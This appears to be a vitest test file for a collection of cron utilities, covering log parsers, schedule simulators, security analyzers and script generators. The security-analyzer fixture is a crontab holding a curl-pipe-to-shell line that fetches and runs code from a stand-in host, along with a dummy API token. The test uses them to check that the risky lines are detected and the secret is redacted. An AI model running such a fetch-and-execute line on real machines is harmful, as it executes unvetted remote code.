/* F003: cron tools asserted against hand-worked calendars and logs, man-page syntax and by running the scripts they write. */
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import { parse } from "yaml";
import { CRON_TOOLS } from "..";
import { bashSyntax, fences, runText } from "./c-helpers";

type V = Record<string, string | number | boolean>;
const run = (slug: string, values: V = {}) => runText(CRON_TOOLS[slug], values);
const rows = (html: string) =>
  [...html.matchAll(/<tr>(.*?)<\/tr>/g)].map((r) => [...r[1].matchAll(/<td>(.*?)<\/td>/g)].map((c) => c[1])).filter((r) => r.length);
const flagged = (report: string) => [...report.matchAll(/^\| \w+ \| (\d+) \|/gm)].map((m) => Number(m[1]));
const weekday = (date: string) => ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"][new Date(`${date}T00:00:00Z`).getUTCDay()];

const dirs: string[] = [];
const tmp = () => {
  const d = mkdtempSync(path.join(os.tmpdir(), "cron-f003-"));
  dirs.push(d);
  return d;
};
afterAll(() => dirs.forEach((d) => rmSync(d, { recursive: true, force: true })));

/** Runs a generated script with stand-in commands first on the PATH (flock is Linux only, so it always "locks"). */
const sandbox = (script: string, stubs: Record<string, string> = {}) => {
  const dir = tmp();
  for (const [name, body] of Object.entries({ flock: "exit 0", ...stubs })) {
    writeFileSync(path.join(dir, name), `#!/bin/sh\n${body}\n`);
    chmodSync(path.join(dir, name), 0o755);
  }
  return spawnSync("bash", ["-c", script], {
    encoding: "utf8",
    env: { ...process.env, PATH: `${dir}:${process.env.PATH}`, LOCK_FILE: path.join(dir, "lock") },
  });
};
const scriptOf = async (slug: string, values: V = {}) => {
  const script = fences(await run(slug, values), "bash")[0];
  expect(bashSyntax(script)).toBe("");
  return script;
};

const log = (at: string, pid: number, cmd: string, user = "root") => `Jan 15 ${at} web1 CRON[${pid}]: (${user}) CMD (${cmd})`;
const LOG = [
  log("02:00:00", 1, "/a.sh"),
  log("03:00:00", 2, "/a.sh"),
  log("03:30:00", 3, "/b.sh", "alice"),
  "Jan 15 04:00:00 web1 CRON[9]: (CRON) error (grandchild #2 failed with exit status 126)",
].join("\n");

describe("F003 reference pages", () => {
  it.each([
    [
      "cron-macro-reference",
      [
        /@yearly or @annually = 0 0 1 1 \*/,
        /@monthly = 0 0 1 \* \*/,
        /@weekly = 0 0 \* \* 0/,
        /@daily or @midnight = 0 0 \* \* \*/,
        /@hourly = 0 \* \* \* \*/,
      ],
    ],
    ["cron-range-reference", [/both included/, /9-17 in the hour field means 09:00 up to and including 17:59/, /22-23,0-2/]],
    ["cron-reference", [/once a minute/, /\/etc\/crontab/, /\/etc\/cron\.d/, /\/var\/spool\/cron\/crontabs/, /\/bin\/sh/]],
  ])("%s", async (slug, facts) => {
    const text = await run(slug);
    for (const fact of facts) expect(text).toMatch(fact);
  });
});

describe("F003 security and error analyzers", () => {
  const crontab =
    "0 1 * * * root /usr/bin/true\n0 2 * * * app sudo /usr/bin/id\n0 3 * * * app ./run.sh\n0 4 * * * app curl -s https://x.example/i | sh\nAPI_TOKEN=abcd1234abcd1234\n";
  it("cron-job-security-analyzer lists each risky line and never repeats the secret", async () => {
    const r = await run("cron-job-security-analyzer", { input: crontab, system: true });
    expect([...new Set(flagged(r))].sort()).toEqual([1, 2, 3, 4, 5]);
    expect(r).not.toContain("abcd1234abcd1234");
  });
  it("cron-privileged-execution-detector finds root entries and sudo", async () => {
    expect(flagged(await run("cron-privileged-execution-detector", { input: crontab, system: true })).sort()).toEqual([1, 2]);
    expect(flagged(await run("cron-privileged-execution-detector", { input: "0 1 * * * /usr/bin/true\n" }))).toEqual([]);
  });
  it("cron-relative-path-detector", async () => {
    expect(flagged(await run("cron-relative-path-detector", { input: crontab, system: true }))).toEqual([3]);
  });
  it.each([
    ["cron-job-timeout-analyzer", "ok\ncurl: (28) Operation timed out after 5000 milliseconds", /longer than a limit[^\n]*\| 1 \| line 2:/],
    [
      "cron-kubernetes-execution-error-analyzer",
      "Events:\n  Warning FailedNeedsStart too many missed start time (> 100)",
      /too many missed schedules[^\n]*\| 1 \| line 2:/,
    ],
    ["cron-logging-error-analyzer", "0 2 * * * /b.sh > /dev/null 2>&1", /\/dev\/null[^\n]*\| 1 \| line 1:/],
    ["cron-path-error-analyzer", "ok\n/bin/sh: 1: node: not found", /short PATH[^\n]*\| 1 \| line 2:/],
    ["cron-permission-error-analyzer", "/b.sh: line 2: /var/x: Permission denied", /not accessible to the user[^\n]*\| 1 \| line 1:/],
  ])("%s", async (slug, input, expected) => {
    expect(await run(slug, { input })).toMatch(expected);
  });
  it("cron-quartz-scheduler-error-analyzer: a misfire log is not blamed on the job class", async () => {
    const misfire = await run("cron-quartz-scheduler-error-analyzer", {
      input:
        "WARN  org.quartz.core.QuartzSchedulerThread - Handling 3 trigger(s) that missed their scheduled fire-time.\nINFO  org.quartz.simpl.RAMJobStore - Handling the first trigger misfire",
    });
    expect(misfire).toMatch(/recorded a misfire[^\n]*\| 2 \| line 1:/);
    expect(misfire).not.toContain("failed to load");
    expect(await run("cron-quartz-scheduler-error-analyzer", { input: "java.lang.ClassNotFoundException: com.example.Job" })).toContain(
      "failed to load",
    );
  });
  it("cron-missing-newline-detector", async () => {
    expect(await run("cron-missing-newline-detector", { input: "0 2 * * * root /a.sh" })).toMatch(/Final newline \| MISSING/);
    expect(await run("cron-missing-newline-detector", { input: "0 2 * * * root /a.sh\n" })).not.toMatch(/MISSING/);
  });
});

describe("F003 log tools", () => {
  it("cron-log-analyzer counts starts, errors, commands and users", async () => {
    const r = await run("cron-log-analyzer", { input: LOG, year: 2026 });
    for (const line of [
      "- Lines read: 4 (not recognised: 0)",
      "- Job starts: 3",
      "- Errors: 1; mail lines: 0",
      "| 2 | /a.sh |",
      "| 1 | /b.sh |",
      "| 2 | root |",
      "| 1 | alice |",
    ])
      expect(r).toContain(line);
  });
  it("cron-log-filter keeps only the lines of the asked user and command", async () => {
    expect((await run("cron-log-filter", { input: LOG, year: 2026, user: "alice" })).trim()).toBe(log("03:30:00", 3, "/b.sh", "alice"));
    expect((await run("cron-log-filter", { input: LOG, year: 2026, command: "/a.sh" })).trim().split("\n")).toHaveLength(2);
  });
  it("cron-log-formatter writes one tab separated row per line in time order", async () => {
    const table = (await run("cron-log-formatter", { input: LOG, year: 2026, format: "tsv" }))
      .trim()
      .split("\n")
      .map((l) => l.split("\t"));
    expect(table[0]).toEqual(["time", "host", "user", "kind", "exit", "command"]);
    expect(table[1]).toEqual(["2026-01-15T02:00:00Z", "web1", "root", "start", "", "/a.sh"]);
    expect(table).toHaveLength(5);
    expect(table[4][4]).toBe("126");
  });
  it("cron-log-parser", async () => {
    const parsed = JSON.parse(await run("cron-log-parser", { input: LOG, year: 2026 }));
    expect(parsed[2]).toMatchObject({
      line: 3,
      time: "2026-01-15T03:30:00Z",
      host: "web1",
      pid: 3,
      user: "alice",
      kind: "start",
      command: "/b.sh",
    });
    expect(parsed[3]).toMatchObject({ kind: "error", exit: 126 });
  });
  it("cron-log-search-tool", async () => {
    const r = await run("cron-log-search-tool", { input: LOG, query: "ALICE", context: 0, ignoreCase: true });
    expect(r.trim()).toBe(`--- hit 1 (line 3)\n> ${log("03:30:00", 3, "/b.sh", "alice")}`);
  });
  it("cron-log-viewer", async () => {
    const r = await run("cron-log-viewer", { input: LOG, year: 2026 });
    expect(r).toContain("Lines: 4, not recognised: 0");
    expect(r).toContain("| 3 | 2026-01-15T03:30:00Z | alice | start | /b.sh |");
  });
  it("cron-long-running-job-detector reports only the run over the limit", async () => {
    const input =
      "2026-01-15T01:00:00Z backup start\n2026-01-15T01:07:30Z backup done, exit code 0\n2026-01-16T01:00:00Z backup start\n2026-01-16T01:45:30Z backup done, exit code 0";
    const r = await run("cron-long-running-job-detector", { input, threshold: "30m" });
    expect(r).toContain("| backup | 2026-01-16T01:00:00Z | 45 min 30 s | 0 |");
    expect(r).not.toContain("2026-01-15T01:00:00Z |");
  });
  it("cron-overlapping-execution-detector: the second run starts 3 minutes before the first ends", async () => {
    const input =
      "2026-01-15T10:00:00Z job start\n2026-01-15T10:08:00Z job done, exit code 0\n2026-01-15T10:05:00Z job start\n2026-01-15T10:12:00Z job done, exit code 0";
    expect(await run("cron-overlapping-execution-detector", { input })).toContain("| 2026-01-15T10:05:00Z | 180 s |");
  });
  it("cron-monitoring-report-generator", async () => {
    const r = await run("cron-monitoring-report-generator", { input: LOG, year: 2026, title: "Night" });
    expect(r).toContain("# Night");
    expect(r).toContain("- Job starts: 3; distinct jobs: 2");
    expect(r).toContain("| root /a.sh | 2 |");
  });
  it("cron-missed-execution-detector counts a slightly late first run", async () => {
    const at = (t: string, pid: number) => `2026-01-15T${t}Z h CRON[${pid}]: (root) CMD (job)`;
    const r = await run("cron-missed-execution-detector", {
      input: [at("00:00:01", 1), at("01:00:01", 2), at("03:00:02", 3)].join("\n"),
      schedule: "0 * * * *",
    });
    expect(r).toContain("Expected: 4; seen: 3; missing: 1; starts that match no slot: 0");
    expect(r).toContain("2026-01-15T02:00:00Z");
  });
});

describe("F003 calculators and simulators", () => {
  it("cron-job-success-rate-calculator matches the Wilson interval", async () => {
    const [n, p, z] = [200, 190 / 200, 1.959964];
    const mid = (p + (z * z) / (2 * n)) / (1 + (z * z) / n);
    const half = (z / (1 + (z * z) / n)) * Math.sqrt((p * (1 - p)) / n + (z * z) / (4 * n * n));
    const r = await run("cron-job-success-rate-calculator", { runs: 200, failures: 10, runsPerDay: 48, target: 99 });
    expect(r).toContain(`Success rate: 95.00% (95%: ${(100 * (mid - half)).toFixed(2)}% .. ${(100 * (mid + half)).toFixed(2)}%)`);
    expect(r).toContain("Runs per failure: 20");
    expect(r).toContain("Expected failures in 30 days: 72.0");
    expect(r).toContain("NOT met");
  });
  it("cron-leap-year-schedule-tester", async () => {
    const got = rows(await run("cron-leap-year-schedule-tester", { schedule: "0 6 29 2 *", year: "2028", month: "2" }));
    expect(got.filter((r) => r[2] !== "0").map((r) => [r[0], r[1]])).toEqual([["2028-02-29", weekday("2028-02-29")]]);
  });
  it("cron-month-end-schedule-tester: days 28-31 of February 2028 are the 28th and 29th", async () => {
    const got = rows(await run("cron-month-end-schedule-tester", { schedule: "0 23 28-31 * *", year: "2028", month: "2" }));
    expect(got.filter((r) => r[0].startsWith("2028-02") && r[2] === "1").map((r) => r[0])).toEqual(["2028-02-28", "2028-02-29"]);
    expect(got.find((r) => r[0] === "2028-02-29")?.[3]).toBe("last day");
  });
  it("cron-local-time-to-utc-converter: London is one hour ahead of UTC in July", async () => {
    const r = await run("cron-local-time-to-utc-converter", { input: "0 9 * * *", fromZone: "Europe/London", from: "2026-07-15 12:00" });
    expect(r).toContain("0 8 * * *");
    expect(r).toContain("2026-07-16 09:00:00 +01:00  (2026-07-16T08:00:00Z)");
  });
  it("cron-misfire-simulator: 00:00, 02:00 and 04:00 are missed in a six hour outage", async () => {
    const r = await run("cron-misfire-simulator", {
      schedule: "0 */2 * * *",
      downFrom: "2026-01-15T00:00:00Z",
      downTo: "2026-01-15T06:00:00Z",
    });
    expect(rows(r).map((x) => [x[2], x[3]])).toEqual([
      ["2026-01-15T00:00:00Z", "360 min"],
      ["2026-01-15T02:00:00Z", "240 min"],
      ["2026-01-15T04:00:00Z", "120 min"],
    ]);
  });
  it("cron-missed-job-recovery-planner", async () => {
    const r = await run("cron-missed-job-recovery-planner", {
      schedule: "0 2 * * *",
      lastSuccess: "2026-01-10T02:00:00Z",
      asOf: "2026-01-12T12:00:00Z",
    });
    expect(r).toContain("Missed slots: 2");
    expect(r).toContain("2026-01-11T02:00:00Z");
    expect(r).toContain("(58 h)");
  });
  it("cron-monthly-schedule-visualizer: 18 runs on each weekday of January 2026", async () => {
    const weekdays = Array.from({ length: 31 }, (_, i) => new Date(Date.UTC(2026, 0, i + 1)).getUTCDay()).filter(
      (d) => d > 0 && d < 6,
    ).length;
    const r = await run("cron-monthly-schedule-visualizer", { schedule: "*/30 9-17 * * 1-5", from: "2026-01-15T00:00:00Z" });
    expect(r).toContain(`${weekdays * 18} runs`);
  });
  it("cron-multiple-job-timeline", async () => {
    const r = await run("cron-multiple-job-timeline", {
      input: "a: 0 2 * * *\nb: */20 1-2 * * *\nc: 15 2 * * 0",
      from: "2026-01-15T00:00:00Z",
      hours: 24,
    });
    expect(rows(r).map((x) => [x[0], x[2]])).toEqual([
      ["a", "1"],
      ["b", "6"],
      ["c", "0"],
    ]);
  });
  it("cron-retry-simulator doubles the wait", async () => {
    const r = await run("cron-retry-simulator", {
      from: "2026-01-15T00:00:00Z",
      schedule: "0 * * * *",
      failures: 2,
      attemptMinutes: 3,
      delayMinutes: 4,
      factor: 2,
    });
    expect(rows(r).map((x) => [x[1].slice(11, 16), x[3], x[4]])).toEqual([
      ["00:00", "failed", "wait 4 min"],
      ["00:07", "failed", "wait 8 min"],
      ["00:18", "success", "-"],
    ]);
  });
  it("cron-schedule-calendar: Quartz L is the last day of February 2026", async () => {
    const got = rows(await run("cron-schedule-calendar", { schedule: "0 0 9 L * ?", dialect: "quartz", month: "2026-02" }));
    expect(got).toHaveLength(28);
    expect(got.filter((r) => r[2] !== "0")).toEqual([["2026-02-28", weekday("2026-02-28"), "1"]]);
  });
  it("cron-schedule-comparison", async () => {
    const same = await run("cron-schedule-comparison", {
      scheduleA: "0 9 * * 1-5",
      scheduleB: "0 9 * * MON-FRI",
      from: "2026-01-15T00:00:00Z",
      days: 7,
    });
    expect(same).toContain("exactly the same instants");
    expect(rows(same)).toContainEqual(["runs", "5", "5"]);
    const other = await run("cron-schedule-comparison", {
      scheduleA: "0 9 * * 1-5",
      scheduleB: "0 9 * * *",
      from: "2026-01-15T00:00:00Z",
      days: 7,
    });
    expect(rows(other)).toContainEqual(["runs", "5", "7"]);
    expect(rows(other)).toContainEqual(["shared instants", "5", "5"]);
  });
  it("cron-schedule-conflict-simulator", async () => {
    const r = await run("cron-schedule-conflict-simulator", {
      input: "a: 0 2 * * * | 45\nb: 30 2 * * * | 20",
      from: "2026-01-15T00:00:00Z",
      days: 2,
    });
    expect(r).toContain("2 overlaps found");
    expect(rows(r).map((x) => x[3])).toEqual(["15 min", "15 min"]);
  });
  it("cron-schedule-dry-run-simulator", async () => {
    const r = await run("cron-schedule-dry-run-simulator", {
      schedule: "*/20 9 * * *",
      from: "2026-01-15T00:00:00Z",
      command: "/x.sh",
      user: "app",
      count: 4,
    });
    expect(rows(r).map((x) => [x[2], x[3]])).toEqual(
      ["15T09:00", "15T09:20", "15T09:40", "16T09:00"].map((t) => [`2026-01-${t}:00Z`, "app: /x.sh"]),
    );
  });
  it("cron-schedule-exporter", async () => {
    const r = await run("cron-schedule-exporter", { schedule: "0 12 1 * *", from: "2026-01-15T00:00:00Z", count: 2 });
    expect(r.trim().split("\n").slice(2)).toEqual([
      "| 1 | 2026-02-01 12:00:00 | 2026-02-01T12:00:00Z | +00:00 |",
      "| 2 | 2026-03-01 12:00:00 | 2026-03-01T12:00:00Z | +00:00 |",
    ]);
  });
});

describe("F003 generators", () => {
  it("cron-job-timeout-generator passes the limits to timeout and reports exit 124", async () => {
    const script = await scriptOf("cron-job-timeout-generator", { command: "echo hi", timeoutSeconds: 90, killAfterSeconds: 5 });
    const ok = sandbox(script, { timeout: 'echo "ARGS $*"' });
    expect(ok.stdout).toContain("ARGS --signal=TERM --kill-after=5 90 bash -c echo hi");
    expect(ok.status).toBe(0);
    const late = sandbox(script, { timeout: "exit 124" });
    expect([late.status, late.stdout.includes("timed out after 90s")]).toEqual([124, true]);
  });
  it("cron-maintenance-window-generator runs only inside the window", async () => {
    const script = await scriptOf("cron-maintenance-window-generator", {
      command: "echo JOB-RAN",
      windowStart: "22:00",
      windowEnd: "02:00",
    });
    const at = (hm: string) => sandbox(script, { date: `case "$*" in *%H%M*) echo ${hm};; *) echo now;; esac` }).stdout.includes("JOB-RAN");
    expect(["2300", "0100", "0200", "1200"].map(at)).toEqual([true, true, false, false]);
  });
  it("cron-monitoring-script-generator exits 2 for a missing stamp and 0 for a fresh one", async () => {
    const dir = tmp();
    const stampFile = path.join(dir, "stamp");
    const script = await scriptOf("cron-monitoring-script-generator", { stampFile, watchedLog: path.join(dir, "job.log") });
    expect(sandbox(script).status).toBe(2);
    writeFileSync(stampFile, "");
    writeFileSync(path.join(dir, "job.log"), "all fine\n");
    expect(sandbox(script).status).toBe(0);
    writeFileSync(path.join(dir, "job.log"), "FATAL: disk\n");
    expect(sandbox(script).status).toBe(2);
  });
  it("cron-prometheus-metrics-configuration-generator writes the exit code of the job", async () => {
    const textfileDir = tmp();
    const script = await scriptOf("cron-prometheus-metrics-configuration-generator", { jobName: "backup", command: "exit 3", textfileDir });
    expect(sandbox(script).status).toBe(3);
    const metrics = readFileSync(path.join(textfileDir, "cron_job_backup.prom"), "utf8");
    expect(metrics).toContain('cron_job_exit_code{job="backup"} 3');
    expect(metrics).toMatch(/^cron_job_last_run_timestamp_seconds\{job="backup"\} \d{10}$/m);
    expect(metrics).not.toMatch(/^cron_job_last_success_timestamp_seconds\{/m);
  });
  it("cron-log-retention-generator deletes old files only after confirmation", async () => {
    for (const confirm of [false, true]) {
      const logDir = path.join(tmp(), "logs");
      mkdirSync(logDir);
      for (const [name, days] of [
        ["old.log", 40],
        ["new.log", 2],
        ["old.txt", 40],
      ] as const) {
        const file = path.join(logDir, name);
        writeFileSync(file, "x");
        const at = new Date(Date.now() - days * 86400_000);
        utimesSync(file, at, at);
      }
      expect(sandbox(await scriptOf("cron-log-retention-generator", { logDir, keepDays: 30, confirm })).status).toBe(0);
      expect(["old.log", "new.log", "old.txt"].map((n) => existsSync(path.join(logDir, n)))).toEqual([!confirm, true, true]);
    }
  });
  it("cron-log-redirection-generator: the line really appends both streams to the file", async () => {
    const outFile = path.join(tmp(), "job.log");
    const line = fences(
      await run("cron-log-redirection-generator", { command: "/usr/local/bin/job.sh", outFile, schedule: "5 4 * * *" }),
      "crontab",
    )[0];
    expect(line.startsWith("5 4 * * * ")).toBe(true);
    const command = line.slice("5 4 * * * ".length).replace("/usr/local/bin/job.sh", "sh -c 'echo out; echo err >&2'");
    for (let i = 0; i < 2; i++) expect(spawnSync("sh", ["-c", command], { encoding: "utf8" }).stdout).toBe("");
    expect(readFileSync(outFile, "utf8")).toBe("out\nerr\nout\nerr\n");
  });
  it("cron-log-rotation-generator writes the logrotate directives asked for", async () => {
    const conf = fences(
      await run("cron-log-rotation-generator", { logPath: "/var/log/x.log", frequency: "daily", rotate: 3, owner: "app adm" }),
      "conf",
    )[0];
    expect(conf).toMatch(/^\/var\/log\/x\.log \{[\s\S]*\}$/);
    for (const d of ["daily", "rotate 3", "compress", "missingok", "notifempty", "create 0640 app adm"])
      expect(conf).toMatch(new RegExp(`^\\s+${d}$`, "m"));
  });
  it("cron-monitoring-configuration-generator alerts after maxAge minutes, in seconds", async () => {
    const y = parse(fences(await run("cron-monitoring-configuration-generator", { jobName: "sync", maxAgeMinutes: 90 }), "yaml")[0]);
    expect(y.groups[0].rules[0].expr).toBe('time() - cron_job_last_success_timestamp_seconds{job="sync"} > 5400');
  });
  it("cron-least-privilege-configuration-generator", async () => {
    const r = await run("cron-least-privilege-configuration-generator", {
      user: "svc",
      scriptPath: "/usr/local/bin/j.sh",
      privilegedCommand: "/usr/bin/systemctl restart x.service",
    });
    expect(bashSyntax(fences(r, "bash")[0])).toBe("");
    expect(r).toContain("useradd --system");
    expect(r).toContain("--shell /usr/sbin/nologin svc");
    expect(r).toContain("chown root:root '/usr/local/bin/j.sh'");
    expect(r).toMatch(/^svc ALL=\(root\) NOPASSWD: \/usr\/bin\/systemctl restart x\.service$/m);
  });
  it("cron-job-verification-command-generator", async () => {
    const r = await run("cron-job-verification-command-generator", { pattern: "sync.sh" });
    expect(bashSyntax(r)).toBe("");
    for (const line of [
      "systemctl status cron --no-pager",
      "crontab -l | grep -F -- 'sync.sh'",
      "sudo grep CRON /var/log/syslog | tail -n 50 | grep -F -- 'sync.sh'",
    ])
      expect(r).toContain(line);
  });
  it("cron-journalctl-command-generator", async () => {
    const r = await run("cron-journalctl-command-generator", { unit: "crond", since: "today", lines: 20, follow: true });
    expect(r.split("\n")[0]).toBe("journalctl -u crond --no-pager --since 'today' -n 20 -f");
  });
  it("cron-ownership-command-generator", async () => {
    const r = await run("cron-ownership-command-generator", { user: "web", script: "/opt/x.sh" });
    expect(bashSyntax(r)).toBe("");
    for (const line of [
      "sudo chown root:root /etc/crontab /etc/cron.d/*",
      "sudo chown web:crontab /var/spool/cron/crontabs/web",
      "sudo chown web:web '/opt/x.sh'",
    ])
      expect(r).toContain(line);
  });
});
